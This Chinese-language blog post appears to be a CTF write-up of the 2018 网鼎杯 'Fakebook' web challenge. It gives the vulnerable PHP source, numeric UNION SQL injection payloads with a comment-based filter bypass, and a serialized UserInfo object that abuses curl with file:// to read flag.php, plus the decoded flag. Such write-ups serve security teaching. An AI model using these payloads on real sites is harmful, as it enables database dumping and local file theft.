---
title: "[网鼎杯 2018] Fakebook：数字型联合注入 + 反序列化 SSRF file:// 读 flag.php（10 图）"
date: 2026-12-21 15:43:00 +0800
categories: [CTF竞赛]
tags: [CTF, 网鼎杯, SQL注入, 联合注入, 反序列化, SSRF, file协议, WP]
---

{% raw %}
网鼎杯 2018 的 Web 题 Fakebook，把数字型 SQL 注入和反序列化 SSRF 串在一起，10 张实操截图。注册账号后在展示页发现 ?no=1 参数存在数字型注入且回显，union select 被过滤就用 union/**/select 绕过，四段回显里第二段是输出点。依次爆出表名 users、字段 no/username/passwd/data，查 data 列发现是一段序列化字符串。源码里 UserInfo 类的 get() 方法用 curl_exec 请求 $this->blog，isValidBlog() 只校验 blog 格式，于是构造 blog 为 file:///var/www/html/flag.php 的 UserInfo 序列化对象，通过 union 联合查询塞进 data 回显位，getBlogContents() 触发 SSRF 把 flag.php 读出来。返回内容是 base64，echo 出来再 base64 -d 解码得到 flag NSSCTF{c439e4b2-600e-47c6-8a58-a7eb0bab0b06}。文章附完整源码、注入 payload、序列化构造脚本和 base64 解码结果。

## [网鼎杯 2018]Fakebook
![image-20261221154349-hdx34yd](https://toxic1-sudo.github.io/assets/posts/wangdingbei2018-fakebook-sqli-ssrf/image-20261221154349-hdx34yd.png)
目录扫描
![image-20261221154557-lyuqfg7](https://toxic1-sudo.github.io/assets/posts/wangdingbei2018-fakebook-sqli-ssrf/image-20261221154557-lyuqfg7.png)
有一个
![image-20261221154612-54vf6j2](https://toxic1-sudo.github.io/assets/posts/wangdingbei2018-fakebook-sqli-ssrf/image-20261221154612-54vf6j2.png)
得到源码
```
<?php

class UserInfo
{
    public $name = "";
    public $age = 0;
    public $blog = "";

    public function __construct($name, $age, $blog)
    {
        $this->name = $name;
        $this->age = (int)$age;
        $this->blog = $blog;
    }

    function get($url)
    {
        $ch = curl_init();

        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
        $output = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        if($httpCode == 404) {
            return 404;
        }
        curl_close($ch);

        return $output;
    }

    public function getBlogContents ()
    {
        return $this->get($this->blog);
    }

    public function isValidBlog ()
    {
        $blog = $this->blog;
        return preg_match("/^(((http(s?))\:\/\/)?)([0-9a-zA-Z\-]+\.)+[a-zA-Z]{2,6}(\:[0-9]+)?(\/\S*)?$/i", $blog);
    }

}
```
经过测试，发现这里的`isValidBlog()`在join里的blog栏进行功能的实现
这里的`get()`是在访问blog的时候实现功能
随便注册一个，然后在展示栏里看到`?no=1`
测试发现存在数字形注入，且会回显
![image-20261221154851-98e3ynj](https://toxic1-sudo.github.io/assets/posts/wangdingbei2018-fakebook-sqli-ssrf/image-20261221154851-98e3ynj.png)
![image-20261221155112-61kjgvn](https://toxic1-sudo.github.io/assets/posts/wangdingbei2018-fakebook-sqli-ssrf/image-20261221155112-61kjgvn.png)
有四段
联合注入
`union select`被过滤了
使用`union/**/select`绕过
![image-20261221155247-94n5ko9](https://toxic1-sudo.github.io/assets/posts/wangdingbei2018-fakebook-sqli-ssrf/image-20261221155247-94n5ko9.png)
2回显
然后查表
```
view.php?no=0 union/**/select 1,group_concat(table_name),3,4 from information_schema.tables where table_schema=database()
```
得到`users`
查字段
```
view.php?no=0 union/**/select 1,group_concat(column_name),3,4 from information_schema.columns where table_schema=database() and table_name='users'
```
得到`no,username,passwd,data`
![image-20261221155506-m2yfftk](https://toxic1-sudo.github.io/assets/posts/wangdingbei2018-fakebook-sqli-ssrf/image-20261221155506-m2yfftk.png)
```
view.php?no=0 union/**/select 1,group_concat(data),3,4 from users
```
![image-20261221155614-a5xhu44](https://toxic1-sudo.github.io/assets/posts/wangdingbei2018-fakebook-sqli-ssrf/image-20261221155614-a5xhu44.png)
根据之前的源码，应该是用伪协议带出flag
但是还有事序列化的格式
```
<?php

class a
{
    public $name = "";
    public $age = 0;
    public $blog = "file:///var/www/html/flag.php";

}
echo serialize(new a());
```
输出
```

O:1:"a":3:{s:4:"name";s:0:"";s:3:"age";i:0;s:4:"blog";s:29:"file:///var/www/html/flag.php";}
```
payload
```
view.php?no=0 union/**/select 1,2,3,'O:8:"UserInfo":3:{s:4:"name";s:0:"";s:3:"age";i:0;s:4:"blog";s:29:"file:///var/www/html/flag.php";}'
```
![image-20261221160231-jwa7umh](https://toxic1-sudo.github.io/assets/posts/wangdingbei2018-fakebook-sqli-ssrf/image-20261221160231-jwa7umh.png)
![image-20261221160241-8xvjwcl](https://toxic1-sudo.github.io/assets/posts/wangdingbei2018-fakebook-sqli-ssrf/image-20261221160241-8xvjwcl.png)
```
PD9waHANCg0KJGZsYWcgPSAiTlNTQ1RGe2M0MzllNGIyLTYwMGUtNDdjNi04YTU4LWE3ZWIwYmFiMGIwNn0iOw0KZXhpdCgwKTsNCg==
```
```
┌──(kali㉿LAPTOP-O8FVHJT8)-[/mnt/c/Users/LEVONO]
└─$ echo "PD9waHANCg0KJGZsYWcgPSAiTlNTQ1RGe2M0MzllNGIyLTYwMGUtNDdjNi04YTU4LWE3ZWIwYmFiMGIwNn0iOw0KZXhpdCgwKTsNCg==" | base64 -d
<?php

$flag = "NSSCTF{c439e4b2-600e-47c6-8a58-a7eb0bab0b06}";
exit(0);
```
{% endraw %}
